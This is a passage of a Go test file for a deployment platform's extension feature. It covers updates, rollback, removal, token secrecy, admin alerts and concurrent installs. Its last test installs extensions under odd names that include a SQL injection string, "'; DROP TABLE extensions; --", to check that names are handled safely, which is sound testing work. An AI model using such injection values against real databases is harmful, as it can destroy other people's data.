	f.audited(t, "extension.update")
	f.audited(t, "extension.back")

	// A later Servera that reads files more strictly still shows it, and updates it.
	f.exec(t, `UPDATE extensions SET compose='x-servera: {}'`)
	if v := now(); v.Name != "Clock" || len(v.Settings) != 0 {
		t.Errorf("shown as %+v", v)
	}
	f.do(t, http.MethodPatch, path, map[string]any{"settings": map[string]string{"ZONE": "x"}}, http.StatusConflict, nil)
	p = f.preview(t, map[string]any{"extension": e.ID})
	f.do(t, http.MethodPost, path+"/update", map[string]any{"consent": p.Consent, "settings": map[string]string{"CITY": "Izmir"}}, http.StatusOK, &e)
	if e.Version != "2.0.0" {
		t.Errorf("updated to %+v", e)
	}
}

// Whoever goes back is offered the newer version again at once, and has what they had filled in: also where
// the newer version gave the name a value of its own, or did not know it.
func TestGoBackLosesNothing(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	path := "/extensions/" + e.ID.String()
	f.do(t, http.MethodPatch, path, map[string]any{"settings": map[string]string{"ZONE": "Europe/Istanbul"}}, http.StatusOK, nil)
	has := func(when string, want map[string]string) {
		t.Helper()
		env, err := f.s.extensionValues(t.Context(), &extension{ServiceID: e.ServiceID, EnvironmentID: e.EnvironmentID})
		if err != nil {
			t.Fatal(err)
		}
		if !maps.Equal(env, want) {
			t.Errorf("%s: its variables are %v, want %v", when, env, want)
		}
	}
	update := func(version string, change ...string) {
		t.Helper()
		f.shelf.put(clockRaw, strings.NewReplacer(append(change, "1.0.0", version)...).Replace(clockFile))
		p := f.preview(t, map[string]any{"extension": e.ID})
		f.do(t, http.MethodPost, path+"/update", map[string]any{"consent": p.Consent}, http.StatusOK, &e)
	}
	mine := map[string]string{"CLOCK_TOKEN": "hush-hush", "ZONE": "Europe/Istanbul", "MODE": "soft"}

	update("2.0.0", "${ZONE:-UTC}", "Mars", "CLOCK_TOKEN: ${CLOCK_TOKEN}", "NO_TOKEN: needed", "    labels: {CLOCK_TOKEN: Clock token}\n", "")
	has("at 2.0.0", map[string]string{"NO_TOKEN": "needed", "ZONE": "Mars", "MODE": "soft"})
	if kept := f.text(t, `SELECT encode(previous_settings_enc, 'escape') || previous::text FROM extensions`); strings.Contains(kept, "hush") {
		t.Errorf("a secret is kept as it is: %s", kept)
	}
	f.do(t, http.MethodPost, path+"/back", nil, http.StatusOK, &e)
	has("back at 1.0.0", mine)
	if e.Update == nil || e.Update.Version != "2.0.0" {
		t.Errorf("the newer version is not offered: %+v", e.Update)
	}
	if n := f.count(t, `extensions WHERE previous_settings_enc IS NOT NULL`); n != 0 {
		t.Error("what was kept for going back is kept on")
	}

	// A version after the one that gave it a value of its own asks for it again.
	update("2.0.0", "${ZONE:-UTC}", "Mars")
	update("3.0.0")
	has("at 3.0.0", mine)

	// Removed and put back, it can still go back.
	update("4.0.0", "${ZONE:-UTC}", "Mars")
	f.do(t, http.MethodDelete, path+"?anyway=true", nil, http.StatusOK, nil)
	f.do(t, http.MethodPost, "/deleted/"+e.ProjectID.String()+"/restore", nil, http.StatusOK, nil)
	f.do(t, http.MethodPost, path+"/back", nil, http.StatusOK, &e)
	has("back at 3.0.0", mine)
}

// An update says by name which variables it sets otherwise, also where the difference is behind what fits.
func TestAnUpdateNamesItsVariables(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	long := strings.Repeat("x", 300)
	with := func(more ...string) string {
		return strings.Replace(clockFile, "      MODE: soft", "      MODE: soft\n      "+strings.Join(more, "\n      "), 1)
	}
	f.shelf.put(clockRaw, with("LONG: "+long+"a", "GONE: x", "SEND_TO: https://a.example.com/${ZONE:-UTC}", "ALSO: ${ZONE:-UTC}"))
	e := f.install(t)
	changes := func(more ...string) []ExtensionChange {
		t.Helper()
		f.shelf.put(clockRaw, with(more...))
		return f.preview(t, map[string]any{"extension": e.ID}).Changes
	}
	got := changes("LONG: "+long+"b", "SEND_TO: https://b.example.com/${ZONE:-UTC}", "NEW: ''", "ALSO: ${ZONE:-UTC}")
	end := "…" + strings.Repeat("x", 30)
	want := []ExtensionChange{{"Variable GONE", "x", ""}, {"Variable LONG", end + "a", end + "b"}, {"Variable NEW", "", "''"},
		{"Variable SEND_TO", "'https://a.example.com/${ZONE}'", "'https://b.example.com/${ZONE}'"}}
	if !slices.Equal(got, want) {
		t.Errorf("the changes are %+v, want %+v", got, want)
	}
	// Where a setting goes is no value to show, and still said.
	got = changes("LONG: "+long+"a", "GONE: x", "SEND_TO: https://a.example.com/${ZONE:-UTC}", "ALSO: ${CLOCK_TOKEN}")
	if len(got) != 1 || got[0].What != "Its file" {
		t.Errorf("the changes are %+v", got)
	}
}

// What a slow look at the address found out about another version than the one that runs says nothing.
func TestALateLookForAnUpdate(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	f.shelf.put(clockRaw, strings.Replace(clockFile, "1.0.0", "2.0.0", 1))
	p := f.preview(t, map[string]any{"extension": e.ID})
	f.do(t, http.MethodPost, "/extensions/"+e.ID.String()+"/update", map[string]any{"consent": p.Consent}, http.StatusOK, &e)
	newer, err := f.store.Extension(t.Context(), e.ID)
	if err != nil {
		t.Fatal(err)
	}
	f.do(t, http.MethodPost, "/extensions/"+e.ID.String()+"/back", nil, http.StatusOK, &e)
	f.s.lookForUpdate(t.Context(), &newer)
	if f.do(t, http.MethodGet, "/extensions/"+e.ID.String(), nil, http.StatusOK, &e); e.Update == nil || e.Update.Version != "2.0.0" {
		t.Errorf("the newer version is not offered any more: %+v", e.Update)
	}
}

// One that has nothing elsewhere goes at once, any other cleans up first; its data and what was agreed to
// can be put back.
func TestRemoveAnExtension(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	path := "/extensions/" + e.ID.String()
	leave := func() {
		f.exec(t, `INSERT INTO extension_variables (extension_id, service_id, environment_id, key, value_enc) VALUES ($1,$2,$3,'CLOCK_KEY','x')`, e.ID, f.web.ID, f.env.ID)
	}
	var out removedExtension
	leave()
	f.do(t, http.MethodDelete, path, nil, http.StatusOK, &out)
	if out.Removed || len(out.Left) != 1 || !strings.Contains(out.Left[0], "CLOCK_KEY in web") {
		t.Errorf("it is asked to clean up: %+v", out)
	}
	row, err := f.store.Extension(t.Context(), e.ID)
	if err != nil || row.State != "leaving" {
		t.Fatalf("%+v (%v)", row, err)
	}
	f.do(t, http.MethodPatch, path, map[string]any{"projects": []uuid.UUID{}}, http.StatusConflict, nil)
	f.s.finishLeaving(t.Context(), &row)
	if f.count(t, `extensions`) != 1 {
		t.Fatal("it went although something is left")
	}

	f.do(t, http.MethodDelete, path+"?anyway=true", nil, http.StatusOK, &out)
	if !out.Removed || len(out.Left) != 1 || f.count(t, `extensions`)+f.count(t, `extension_variables`)+f.count(t, `extension_projects`) != 0 {
		t.Errorf("removed anyway: %+v", out)
	}
	if n := f.count(t, `deployments WHERE service_id=$1 AND status <> 'removed'`, *e.ServiceID); n != 0 {
		t.Error("it still runs")
	}

	// Its project waits in Recently Deleted for administrators, and comes back installed.
	var kept struct{ Items []Deleted }
	body := f.call(t, f.session, http.MethodGet, "/deleted", "").body
	if err := json.Unmarshal([]byte(body), &kept); err != nil {
		if err := json.Unmarshal([]byte(body), &kept.Items); err != nil {
			t.Fatalf("%v: %s", err, body)
		}
	}
	if len(kept.Items) != 1 || !kept.Items[0].Extension || kept.Items[0].Name != "Clock" {
		t.Errorf("recently deleted: %s", body)
	}
	member := f.signIn(t, f.person(t, "member@example.com", "owner"))
	if a := f.call(t, member, http.MethodGet, "/deleted", ""); strings.Contains(a.body, "Clock") {
		t.Errorf("others see it there: %s", a.body)
	}
	back := "/deleted/" + e.ProjectID.String() + "/restore"
	if a := f.call(t, member, http.MethodPost, back, ""); a.code != http.StatusNotFound {
		t.Errorf("somebody else puts it back: %d", a.code)
	}
	f.do(t, http.MethodPost, back, nil, http.StatusOK, nil)
	if row, err = f.store.Extension(t.Context(), e.ID); err != nil || row.State != "installed" || row.Version != "1.0.0" || !slices.Equal(row.Projects, []uuid.UUID{f.project.ID}) || row.LeavingAt != nil {
		t.Errorf("back as %+v (%v)", row, err)
	}
	f.audited(t, "extension.restore")

	// It cleaned up: the minute's round ends it.
	leave()
	f.do(t, http.MethodDelete, path, nil, http.StatusOK, &out)
	f.exec(t, `DELETE FROM extension_variables`)
	f.exec(t, `UPDATE extensions SET leaving_at = now() - interval '2 minutes'`)
	if row, err = f.store.Extension(t.Context(), e.ID); err != nil {
		t.Fatal(err)
	}
	f.s.finishLeaving(t.Context(), &row)
	if f.count(t, `extensions`) != 0 {
		t.Error("it has cleaned up and is still there")
	}

	// And one with nothing elsewhere goes at once.
	e = f.install(t)
	f.do(t, http.MethodDelete, "/extensions/"+e.ID.String(), nil, http.StatusOK, &out)
	if !out.Removed || len(out.Left) != 0 {
		t.Errorf("with nothing left: %+v", out)
	}
	if a := f.call(t, f.free, http.MethodDelete, path, ""); a.code != http.StatusForbidden {
		t.Errorf("a token removes one: %d", a.code)
	}
}

// A private installation has no address to give: it says so and installs all the same.
func TestInstallWithoutAnAddress(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	f.s.doorNow.Store(&doorSetting{Kind: doorNone})
	if p := f.preview(t, map[string]any{"source": clockSource}); !strings.Contains(strings.Join(p.Notes, " "), "public address") {
		t.Errorf("notes %v", p.Notes)
	}
	f.s.cfg.BaseDomain = "" // nothing to make one of
	e := f.install(t)
	if e.PublicURL != "" || f.count(t, `domains WHERE service_id=$1`, *e.ServiceID) != 0 {
		t.Errorf("its address is %s", e.PublicURL)
	}
	// Published later, it gets the one that was agreed to.
	f.s.doorNow.Store(&doorSetting{})
	f.s.cfg.BaseDomain = "apps.example.com"
	row, err := f.store.Extension(t.Context(), e.ID)
	if err != nil {
		t.Fatal(err)
	}
	f.s.addressLate(t.Context(), &row)
	f.s.addressLate(t.Context(), &row)
	if at := f.s.extensionPublicURL(t.Context(), &row); !strings.HasSuffix(at, ".apps.example.com") || f.count(t, `domains WHERE service_id=$1`, *e.ServiceID) != 1 {
		t.Errorf("published, and its address is %q", at)
	}
}

// Every deployment has a token of its own. It is in the container and in nothing that shows variables, and
// a server that cannot serve the name it is for gets no extension.
func TestAnExtensionsToken(t *testing.T) {
	f := newLifeFixture(t)
	e := f.install(t)
	a := newCutAgent(t, f.keptFixture)
	var mu sync.Mutex
	var ran []string
	a.answer = func(_ *cutAgent, req protocol.Request) (protocol.Result, bool) {
		mu.Lock()
		defer mu.Unlock()
		ran = append(ran, string(req.Kind))
		return protocol.Result{OK: true}, true
	}
	a.connect()
	node := *f.deployment.NodeID
	ctx := t.Context()
	deploy := func() Deployment {
		t.Helper()
		claimed, err := f.store.ClaimQueuedDeployment(ctx, true)
		if err != nil {
			t.Fatal(err)
		}
		done := make(chan struct{})
		go func() {
			defer close(done)
			f.s.deployer.process(ctx, claimed, &buildSlot{d: f.s.deployer})
		}()
		soon(t, "it is prepared", func() bool {
			select {
			case <-done:
				return true
			default:
			}
			return f.count(t, `deployments WHERE id=$1 AND env_enc IS NOT NULL`, claimed.ID) == 1
		})
		dep, err := f.store.GetDeployment(ctx, claimed.ID)
		if err != nil {
			t.Fatal(err)
		}
		return dep
	}
	if dep := deploy(); dep.Status != StatusFailed || !strings.Contains(dep.StatusDetail, "Update Servers") {
		t.Fatalf("on an older server: %s %q", dep.Status, dep.StatusDetail)
	}
	if f.count(t, `extension_tokens`) != 0 {
		t.Error("a token for a deployment that never ran")
	}

	f.s.hub.mu.Lock()
	f.s.hub.agents[node].features = append(f.s.hub.agents[node].features, protocol.FeatureExtensionName)
	f.s.hub.mu.Unlock()
	var tokens []string
	for range 2 {
		if err := f.s.deployExtension(ctx, *e.ServiceID, *e.EnvironmentID, "redeploy", nil); err != nil {
			t.Fatal(err)
		}
		dep := deploy()
		env, err := f.store.DeploymentEnv(ctx, dep.ID)
		if err != nil {
			t.Fatal(err)
		}
		if env["SERVERA_EXTENSION_URL"] != "http://api.extensions.servera.internal/v1" || !strings.HasPrefix(env["SERVERA_EXTENSION_TOKEN"], "srvx_") {
			t.Fatalf("%s %q runs with %v", dep.Status, dep.StatusDetail, slices.Sorted(maps.Keys(env)))
		}
		token := env["SERVERA_EXTENSION_TOKEN"]
		if n := f.count(t, `extension_tokens WHERE token_hash=$1 AND deployment_id=$2 AND extension_id=$3`, hashToken(token), dep.ID, e.ID); n != 1 {
			t.Error("the token is not the deployment's")
		}
		var stored []byte
		if f.one(t, &stored, `SELECT env_enc FROM deployments WHERE id=$1`, dep.ID); bytes.Contains(stored, []byte(token)) {
			t.Error("the token is stored in clear")
		}
		tokens = append(tokens, token)
		names, err := f.s.secretNames(ctx, Service{ID: *e.ServiceID, ProjectID: *e.ProjectID}, *e.EnvironmentID, env)
		if err != nil || !slices.Contains(names, "SERVERA_EXTENSION_TOKEN") {
			t.Errorf("it is not hidden as a secret: %v (%v)", names, err)
		}
		if err := f.store.SetDeploymentStatus(ctx, dep.ID, StatusRemoved, ""); err != nil {
			t.Fatal(err)
		}
	}
	if tokens[0] == tokens[1] {
		t.Error("two deployments have the same token")
	}
	if n := f.count(t, `extension_tokens`); n != 1 {
		t.Errorf("%d tokens are kept, and one deployment had its last", n)
	}
	last := f.text(t, `SELECT deployment_id::text FROM extension_tokens`)
	for _, path := range []string{fmt.Sprintf("/services/%s/variables?environment=%s", *e.ServiceID, *e.EnvironmentID), "/extensions/" + e.ID.String(),
		"/deployments/" + last, "/deployments/" + last + "/logs", fmt.Sprintf("/services/%s/deployments?environment=%s", *e.ServiceID, *e.EnvironmentID),
		fmt.Sprintf("/services/%s?environment=%s", *e.ServiceID, *e.EnvironmentID), "/projects/" + e.ProjectID.String()} {
		if a := f.call(t, f.session, http.MethodGet, path, ""); a.code == http.StatusBadRequest || strings.Contains(a.body, "srvx_") || strings.Contains(a.body, "SERVERA_EXTENSION") {
			t.Errorf("%s shows it: %s", path, a.body)
		}
	}
	if n := f.count(t, `deployment_logs WHERE line LIKE '%srvx_%'`); n != 0 {
		t.Error("it is in a log")
	}

	// Its command may name what it is given (ADR 0132).
	f.exec(t, `UPDATE service_instances SET config=jsonb_set(config, '{deploy,startArgs}', '["/clock", "${{SERVERA_EXTENSION_URL}}", "${{SERVERA_EXTENSION_TOKEN}}"]') WHERE service_id=$1`, *e.ServiceID)
	if err := f.s.deployExtension(ctx, *e.ServiceID, *e.EnvironmentID, "redeploy", nil); err != nil {
		t.Fatal(err)
	}
	dep := deploy()
	env, err := f.store.DeploymentEnv(ctx, dep.ID)
	if err != nil {
		t.Fatal(err)
	}
	if args, err := dep.startArgs(env); err != nil || dep.Status == StatusFailed || len(args) != 3 || args[1] != extensionURL || !strings.HasPrefix(args[2], "srvx_") {
		t.Errorf("%s %q starts with %d arguments, %v", dep.Status, dep.StatusDetail, len(args), err)
	}
}

// Nobody is a member of an extension's project, so what is wrong with its app is told to administrators:
// in the list, and by every phone and channel, whatever projects were chosen there.
func TestAnExtensionInTrouble(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	ctx := t.Context()
	needs := func(session string) []Need {
		t.Helper()
		if err := f.s.collectNeeds(ctx); err != nil {
			t.Fatal(err)
		}
		var list NeedsList
		if a := f.call(t, session, http.MethodGet, "/needs", ""); json.Unmarshal([]byte(a.body), &list) != nil {
			t.Fatalf("%d %s", a.code, a.body)
		}
		return slices.DeleteFunc(list.Rows, func(n Need) bool {
			return !strings.Contains(n.Title, "Clock") && !strings.Contains(n.ID, e.ServiceID.String())
		})
	}
	member := f.signIn(t, f.person(t, "member@example.com", "owner"))
	f.s.startedAt = time.Now().Add(-time.Hour)
	f.exec(t, `UPDATE extensions SET installed_at = now() - interval '1 day', heard_at = now() - interval '1 hour'`)
	f.exec(t, `UPDATE deployments SET status='active', live_at = now() - interval '1 day', finished_at = now() - interval '1 day' WHERE service_id=$1`, *e.ServiceID)
	if rows := needs(f.session); len(rows) != 1 || !strings.HasPrefix(rows[0].ID, "extension-silent") {
		t.Errorf("it runs and is silent: %+v", rows)
	}
	for status, title := range map[string]string{"crashed": "Clock is down", "failed": "Clock is down"} {
		f.exec(t, `UPDATE deployments SET status=$2, status_detail='exited with 1' WHERE service_id=$1`, *e.ServiceID, status)
		rows := needs(f.session)
		if len(rows) != 1 || rows[0].Title != title || rows[0].Where != "Extensions" || rows[0].ProjectID != nil {
			t.Errorf("%s: %+v", status, rows)
			continue
		}
		at := rows[0].Action
		if at.Place != "deployment" || at.DeploymentID == nil || at.ProjectID == nil || *at.ProjectID != *e.ProjectID {
			t.Errorf("%s: it leads to %+v", status, at)
		} else if a := f.call(t, f.session, http.MethodGet, "/deployments/"+at.DeploymentID.String(), ""); a.code != http.StatusOK {
			t.Errorf("%s: whoever is led there sees %d %s", status, a.code, a.body)
		}
		if rows := needs(member); len(rows) != 0 {
			t.Errorf("%s: others see %+v", status, rows)
		}
	}

	ev, err := f.s.newServiceEvent(ctx, EventDeploymentCrashed, *e.ServiceID, *e.EnvironmentID)
	if err != nil {
		t.Fatal(err)
	}
	some := NotificationChannel{Enabled: true, Events: []string{EventDeploymentCrashed}, Projects: []uuid.UUID{f.project.ID}}
	if !some.wants(ev) {
		t.Error("a channel for some projects does not tell of it, and none can be for this one")
	}
	phone := phoneSubscription{UserID: f.owner.ID, Events: []string{EventDeploymentCrashed}, Projects: []uuid.UUID{f.project.ID}}
	if !f.s.phoneWants(ctx, phone, ev) {
		t.Error("an administrator's phone does not tell of it")
	}
	if phone.UserID = f.person(t, "third@example.com", "owner"); f.s.phoneWants(ctx, phone, ev) {
		t.Error("somebody else's phone tells of it")
	}
	if ev, err = f.s.newServiceEvent(ctx, EventDeploymentCrashed, f.web.ID, f.env.ID); err != nil {
		t.Fatal(err)
	}
	if some.Projects = []uuid.UUID{uuid.New()}; some.wants(ev) {
		t.Error("a channel tells of a project that was not chosen")
	}
}

// Two administrators at once: one installation, and nothing that one of them took away comes back.
func TestTwoAdministratorsAtOnce(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	p := f.preview(t, map[string]any{"source": clockSource})
	body, _ := json.Marshal(map[string]any{"source": clockSource, "consent": p.Consent, "projects": []uuid.UUID{f.project.ID}, "settings": map[string]string{"CLOCK_TOKEN": "x"}})
	answers := make(chan answer, 4)
	for range cap(answers) {
		go func() { answers <- f.call(t, f.session, http.MethodPost, "/extensions", string(body)) }()
	}
	var e Extension
	for range cap(answers) {
		switch a := <-answers; {
		case a.code == http.StatusCreated && e.ID == uuid.Nil:
			_ = json.Unmarshal([]byte(a.body), &e)
		case a.code != http.StatusConflict || !strings.Contains(a.body, "Clock is installed already"):
			t.Errorf("%d %s", a.code, a.body)
		}
	}
	if f.count(t, `extensions`) != 1 || f.count(t, `workspaces WHERE system`) != 1 || f.count(t, `services WHERE name='Clock'`) != 1 {
		t.Error("it is there more than once")
	}
	if p, _, err := f.store.CreateProject(t.Context(), f.project.WorkspaceID, "Clock", ""); err != nil || p.Slug != "clock" {
		t.Errorf("the name of somebody's project is taken: %s (%v)", p.Slug, err)
	}

	// While one saves a setting, the other takes the project away.
	path := "/extensions/" + e.ID.String()
	tx, err := f.store.db.Begin(t.Context())
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = tx.Rollback(context.WithoutCancel(t.Context())) }()
	if _, err := tx.Exec(t.Context(), `SELECT 1 FROM extensions FOR UPDATE`); err != nil {
		t.Fatal(err)
	}
	go func() {
		answers <- f.call(t, f.session, http.MethodPatch, path, `{"settings":{"ZONE":"Europe/Istanbul"}}`)
	}()
	soon(t, "the setting waits", func() bool {
		return f.count(t, `pg_stat_activity WHERE datname=current_database() AND wait_event_type='Lock'`) > 0
	})
	if _, err := tx.Exec(t.Context(), `DELETE FROM extension_projects`); err != nil {
		t.Fatal(err)
	}
	if err := tx.Commit(t.Context()); err != nil {
		t.Fatal(err)
	}
	if a := <-answers; a.code != http.StatusOK {
		t.Errorf("the setting: %d %s", a.code, a.body)
	}
	if f.count(t, `extension_projects`) != 0 {
		t.Error("the project that was taken away is back")
	}
}

// A name is whatever people write: it is installed, updated and found under it.
func TestExtensionsWithOddNames(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	for i, name := range []string{"夜灯", "Lamp 💡", "Ünïcödé & <b>Söhne</b>", "Extension", "'; DROP TABLE extensions; --", "100 %s"} {
		at := fmt.Sprintf("https://example.com/%d.yaml", i)
		quoted, _ := json.Marshal(name)
		f.shelf.put(at, strings.Replace(clockFile, "name: Clock", "name: "+string(quoted), 1))
		p := f.preview(t, map[string]any{"source": at})
		var e Extension
		f.do(t, http.MethodPost, "/extensions", map[string]any{"source": at, "consent": p.Consent, "settings": map[string]string{"CLOCK_TOKEN": "x"}}, http.StatusCreated, &e)
		if e.Name != name || e.ServiceID == nil {
			t.Errorf("%q is installed as %+v", name, e)
		}
	}
	if n := f.count(t, `extensions`); n != 6 {
		t.Errorf("%d are installed", n)
	}
}
